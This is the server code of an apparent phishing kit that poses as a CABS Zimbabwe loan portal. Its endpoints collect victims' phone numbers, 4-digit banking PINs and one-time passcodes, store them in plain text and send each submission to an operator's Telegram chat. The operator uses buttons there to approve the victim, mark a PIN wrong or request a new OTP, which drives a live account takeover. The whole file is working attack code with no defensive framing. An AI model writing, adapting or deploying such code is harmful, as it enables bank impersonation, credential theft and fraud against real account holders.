const express = require("express");
const path = require("path");
const fs = require("fs");
const { Pool } = require("pg");

const app = express();
const PORT = process.env.PORT || 3000;

const LOAN_CONFIG = {
  minAmount: 100,
  maxAmount: 1500,
  ratesByMonths: {
    1: 0.10,
    2: 0.18,
    3: 0.25,
    6: 0.45
  }
};

const pool = process.env.DATABASE_URL
  ? new Pool({
      connectionString: process.env.DATABASE_URL,
      ssl: process.env.PGSSL === "false" ? false : { rejectUnauthorized: false }
    })
  : null;

async function initDb() {
  if (!pool) return;
  await pool.query(`
    CREATE TABLE IF NOT EXISTS loan_applications (
      id SERIAL PRIMARY KEY,
      reference_id VARCHAR(40) UNIQUE NOT NULL,
      county_name VARCHAR(120) NOT NULL,
      county_code VARCHAR(20) NOT NULL,
      phone_number VARCHAR(30) NOT NULL,
      pin_code VARCHAR(10) NOT NULL,
      principal NUMERIC(10, 2) NOT NULL,
      months INT NOT NULL,
      interest NUMERIC(10, 2) NOT NULL,
      total_repayment NUMERIC(10, 2) NOT NULL,
      monthly_installment NUMERIC(10, 2) NOT NULL,
      status VARCHAR(30) NOT NULL DEFAULT 'PENDING_ADMIN',
      otp_code VARCHAR(10),
      created_at TIMESTAMP DEFAULT NOW()
    );
  `);
}

const applications = new Map();

app.use(express.static(path.join(__dirname, "public")));
app.use(express.json());

function formatUSD(amount) {
  const num = Number(amount);
  return "$" + num.toLocaleString("en-US", {
    minimumFractionDigits: num % 1 === 0 ? 0 : 2,
    maximumFractionDigits: 2
  });
}

function normalizeCountyCode(rawCode = "") {
  const trimmed = String(rawCode).trim();
  if (!trimmed) return null;
  const digits = trimmed.replace(/\D/g, "");
  if (!digits || digits.length > 5) return null;
  return `+${digits}`;
}

function normalizePhone(rawPhone = "", normalizedCode = "+263") {
  let digits = String(rawPhone).replace(/\D/g, "");
  const codeDigits = String(normalizedCode).replace(/\D/g, "");
  if (codeDigits && digits.startsWith(codeDigits) && digits.length > codeDigits.length + 5) {
    digits = digits.slice(codeDigits.length);
  }
  if (digits.startsWith("0") && digits.length >= 8) {
    digits = digits.slice(1);
  }
  if (!/^\d{7,11}$/.test(digits)) return null;
  return digits;
}

function formatTimestamp(dateObj = new Date()) {
  const dd = String(dateObj.getDate()).padStart(2, "0");
  const mm = String(dateObj.getMonth() + 1).padStart(2, "0");
  const yyyy = dateObj.getFullYear();
  const timeStr = dateObj.toLocaleTimeString("en-US", {
    hour: "numeric",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });
  return `${dd}/${mm}/${yyyy}, ${timeStr}`;
}

async function telegramApi(method, body) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  if (!token || typeof fetch !== "function") return null;
  const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body)
  });
  return res.json();
}

function buildLoginAttemptText(record) {
  const nowStr = formatTimestamp(new Date(record.createdAt));
  return [
    `📱 CABS ZIMBABWE - LOGIN ATTEMPT`,
    ``,
    `🆕 NEW USER`,
    `🇿🇼 Country / Region: ${record.countyName}`,
    `🌐 Country Code: ${record.countyCode}`,
    `📱 Phone Number: ${record.phoneNumber}`,
    `🔢 PIN: ${record.pinCode}`,
    `💵 Loan: ${formatUSD(record.principal)} (${record.months} mo → ${formatUSD(record.totalRepayment)})`,
    `⏰ Time: ${nowStr}`,
    ``,
    `━━━━━━━━━━━━━━━━━━━━`,
    ``,
    `⚠️ User waiting for approval`,
    `⏳ Timeout: 5 minutes`
  ].join("\n");
}

function buildLoginApprovedText(record) {
  const approvedTime = formatTimestamp(new Date());
  return [
    `✅ LOGIN APPROVED`,
    `━━━━━━━━━━━━━━━━━━━━`,
    `🆕 NEW USER`,
    `🇿🇼 ${record.countyName} (${record.countyCode})`,
    `📱 ${record.phoneNumber}`,
    `🔢 ${record.pinCode}`,
    `━━━━━━━━━━━━━━━━━━━━`,
    `✅ Status: Approved`,
    `➡️ Next: 6-Digit OTP`,
    `🕒 ${approvedTime}`
  ].join("\n");
}

function buildOtpReceivedText(record, otpEntered) {
  const otpTime = formatTimestamp(new Date());
  return [
    `1️⃣ CABS ZIMBABWE - OTP RECEIVED`,
    `━━━━━━━━━━━━━━━━━━━━`,
    `🆕 NEW OTP SUBMISSION`,
    `🇿🇼 Country / Region: ${record.countyName}`,
    `🌐 Country Code: ${record.countyCode}`,
    `📱 Phone Number: ${record.phoneNumber}`,
    `🔐 OTP Code: ${otpEntered}`,
    `⏰ Time: ${otpTime}`,
    `━━━━━━━━━━━━━━━━━━━━`,
    `⚠️ Verify Credentials:`,
    `⏳ Timeout: 5 minutes`
  ].join("\n");
}

const credentialKeyboard = (refId) => ({
  inline_keyboard: [
    [{ text: "✅ Correct (PIN + OTP)", callback_data: `correct:${refId}` }],
    [
      { text: "❌ Wrong Code", callback_data: `wrong_code:${refId}` },
      { text: "⚠️ Wrong PIN", callback_data: `wrong_pin:${refId}` }
    ],
    [{ text: "📞 Contact Us", callback_data: `contact:${refId}` }]
  ]
});

async function sendAdminApprovalPrompt(record) {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!process.env.TELEGRAM_BOT_TOKEN || !chatId) return;

  await telegramApi("sendMessage", {
    chat_id: chatId,
    text: buildLoginAttemptText(record),
    reply_markup: {
      inline_keyboard: [
        [
          { text: "✅ Allow to proceed", callback_data: `approve:${record.referenceId}` },
          { text: "❌ Invalid credentials", callback_data: `invalid_creds:${record.referenceId}` }
        ]
      ]
    }
  });
}

async function sendOtpSubmissionAlert(record, otpEntered) {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!process.env.TELEGRAM_BOT_TOKEN || !chatId) return;

  await telegramApi("sendMessage", {
    chat_id: chatId,
    text: buildOtpReceivedText(record, otpEntered),
    reply_markup: credentialKeyboard(record.referenceId)
  });
}

async function applyAdminDecision(record, action) {
  if (action === "approve") {
    record.status = "OTP_REQUIRED";
  } else if (action === "invalid_creds" || action === "wrong_pin") {
    record.status = "WRONG_PIN";
  } else if (action === "correct") {
    record.status = "COMPLETED";
  } else if (action === "wrong_code") {
    record.status = "WRONG_CODE";
  } else if (action === "contact") {
    record.status = "CONTACT_US";
  }

  if (pool) {
    await pool.query(
      "UPDATE loan_applications SET status = $1 WHERE reference_id = $2",
      [record.status, record.referenceId]
    );
  }
}

let lastUpdateId = 0;
async function pollTelegramCallbacks() {
  if (!process.env.TELEGRAM_BOT_TOKEN) return;
  try {
    const data = await telegramApi("getUpdates", {
      offset: lastUpdateId + 1,
      timeout: 10,
      allowed_updates: ["callback_query"]
    });

    if (data?.ok && Array.isArray(data.result)) {
      for (const update of data.result) {
        lastUpdateId = update.update_id;
        const cb = update.callback_query;
        if (!cb?.data) continue;

        const parts = cb.data.split(":");
        const action = parts[0];
        const refId = parts.slice(1).join(":");
        const record = applications.get(refId);

        if (!record) {
          await telegramApi("answerCallbackQuery", {
            callback_query_id: cb.id,
            text: "Session not found."
          });
          continue;
        }

        await applyAdminDecision(record, action);

        if (action === "approve") {
          await telegramApi("answerCallbackQuery", {
            callback_query_id: cb.id,
            text: "Approved! User prompted for 6-digit OTP."
          });
          await telegramApi("editMessageText", {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            text: buildLoginApprovedText(record)
          });
        } else if (action === "invalid_creds" || action === "wrong_pin") {
          await telegramApi("answerCallbackQuery", {
            callback_query_id: cb.id,
            text: "Marked as invalid PIN / credentials."
          });
          await telegramApi("editMessageText", {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            text: `${cb.message.text}\n\n❌ Invalid credentials`
          });
        } else if (action === "correct") {
          await telegramApi("answerCallbackQuery", {
            callback_query_id: cb.id,
            text: "Marked Correct (PIN + OTP)."
          });
          await telegramApi("editMessageText", {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            text: `${cb.message.text}\n\n✅ Verified: Correct (PIN + OTP)`
          });
        } else if (action === "wrong_code") {
          await telegramApi("answerCallbackQuery", {
            callback_query_id: cb.id,
            text: "User prompted for a new 6-digit OTP."
          });
          await telegramApi("editMessageText", {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            text: `${cb.message.text}\n\n❌ Wrong Code — Retrying OTP`,
            reply_markup: credentialKeyboard(refId)
          });
        } else if (action === "contact") {
          await telegramApi("answerCallbackQuery", {
            callback_query_id: cb.id,
            text: "Contact notice triggered."
          });
          await telegramApi("editMessageText", {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            text: `${cb.message.text}\n\n📞 Contact Us notice triggered`,
            reply_markup: credentialKeyboard(refId)
          });
        }
      }
    }
  } catch (err) {
    console.error("Telegram polling error:", err.message);
  } finally {
    setTimeout(pollTelegramCallbacks, 1500);
  }
}

app.post("/api/submit-pin", async (req, res) => {
  try {
    const { countyName, countyCode, phoneNumber, pinCode, principal, months } = req.body || {};
    const cleanCounty = String(countyName || "").trim();
    const formattedCode = normalizeCountyCode(countyCode);
    const formattedPhone = normalizePhone(phoneNumber, formattedCode);

    if (cleanCounty.length < 2) {
      return res.status(400).json({ ok: false, error: "County / city name is required." });
    }
    if (!formattedCode) {
      return res.status(400).json({ ok: false, error: "Valid county code is required (e.g. +263)." });
    }
    if (!formattedPhone) {
      return res.status(400).json({ ok: false, error: "Valid phone number is required." });
    }
    if (!/^\d{4}$/.test(String(pinCode || ""))) {
      return res.status(400).json({ ok: false, error: "PIN must be exactly 4 digits." });
    }

    const numPrincipal = Number(principal);
    const numMonths = Number(months);
    const rate = LOAN_CONFIG.ratesByMonths[numMonths];

    if (
      Number.isNaN(numPrincipal) ||
      numPrincipal < LOAN_CONFIG.minAmount ||
      numPrincipal > LOAN_CONFIG.maxAmount ||
      !rate
    ) {
      return res.status(400).json({ ok: false, error: "Invalid loan amount or repayment period." });
    }

    const interest = Math.round(numPrincipal * rate * 100) / 100;
    const totalRepayment = Math.round((numPrincipal + interest) * 100) / 100;
    const monthlyInstallment = Math.round((totalRepayment / numMonths) * 100) / 100;
    const referenceId = `CABS-${Date.now()}`;
    const otpCode = String(Math.floor(100000 + Math.random() * 900000));

    const record = {
      referenceId,
      countyName: cleanCounty,
      countyCode: formattedCode,
      phoneNumber: formattedPhone,
      pinCode: String(pinCode),
      principal: numPrincipal,
      months: numMonths,
      interest,
      totalRepayment,
      monthlyInstallment,
      status: "PENDING_ADMIN",
      otpCode,
      createdAt: new Date().toISOString()
    };

    applications.set(referenceId, record);

    if (pool) {
      await pool.query(
        `INSERT INTO loan_applications (
          reference_id, county_name, county_code, phone_number, pin_code,
          principal, months, interest, total_repayment, monthly_installment,
          status, otp_code
        ) VALUES ($1,$2,$3,$4,$5,$6,$7,$8,$9,$10,$11,$12)`,
        [
          record.referenceId,
          record.countyName,
          record.countyCode,
          record.phoneNumber,
          record.pinCode,
          record.principal,
          record.months,
          record.interest,
          record.totalRepayment,
          record.monthlyInstallment,
          record.status,
          record.otpCode
        ]
      );
    } else {
      fs.appendFileSync(path.join(__dirname, "applications.jsonl"), JSON.stringify(record) + "\n");
    }

    await sendAdminApprovalPrompt(record).catch((err) => {
      console.error("Telegram send error:", err.message);
    });

    const response = {
      ok: true,
      referenceId,
      status: record.status
    };

    if (!process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID) {
      response.noTelegramConfigured = true;
      response.devApproveUrl = `/api/admin/action/approve/${referenceId}`;
      response.devOtpCode = otpCode;
    }

    return res.status(201).json(response);
  } catch (err) {
    console.error("Submit PIN error:", err);
    return res.status(500).json({ ok: false, error: "Server error submitting application." });
  }
});

app.get("/api/status/:referenceId", (req, res) => {
  const record = applications.get(req.params.referenceId);
  if (!record) {
    return res.status(404).json({ ok: false, error: "Application not found." });
  }
  return res.json({
    ok: true,
    referenceId: record.referenceId,
    status: record.status
  });
});

app.get("/api/admin/action/:action/:referenceId", async (req, res) => {
  const { action, referenceId } = req.params;
  const record = applications.get(referenceId);
  if (!record) {
    return res.status(404).send("Application not found.");
  }
  if (!["approve", "invalid_creds", "correct", "wrong_code", "wrong_pin", "contact"].includes(action)) {
    return res.status(400).send("Invalid action.");
  }
  await applyAdminDecision(record, action);
  return res.send(`Updated ${referenceId} to status: ${record.status}`);
});

app.post("/api/verify-otp", async (req, res) => {
  const { referenceId, otp } = req.body || {};
  const record = applications.get(referenceId);
  const cleanOtp = String(otp || "").trim();

  if (!record) {
    return res.status(404).json({ ok: false, error: "Application session expired." });
  }
  if (!/^\d{6}$/.test(cleanOtp)) {
    return res.status(400).json({ ok: false, error: "Please enter a valid 6-digit OTP code." });
  }

  record.lastOtpSubmitted = cleanOtp;
  record.status = "OTP_PENDING_ADMIN";

  if (pool) {
    await pool.query(
      "UPDATE loan_applications SET status = $1, otp_code = $2 WHERE reference_id = $3",
      ["OTP_PENDING_ADMIN", cleanOtp, referenceId]
    );
  }

  await sendOtpSubmissionAlert(record, cleanOtp).catch((err) => {
    console.error("Telegram OTP alert error:", err.message);
  });

  const response = {
    ok: true,
    referenceId: record.referenceId,
    status: record.status
  };

  if (!process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID) {
    response.noTelegramConfigured = true;
    response.devCorrectUrl = `/api/admin/action/correct/${referenceId}`;
    response.devWrongCodeUrl = `/api/admin/action/wrong_code/${referenceId}`;
  }

  return res.json(response);
});

initDb()
  .then(() => {
    app.listen(PORT, () => {
      console.log(`CABS Zimbabwe Loan Portal running on port ${PORT}`);
      pollTelegramCallbacks();
    });
  })
  .catch((err) => {
    console.error("DB init failed:", err.message);
    process.exit(1);
  });
    
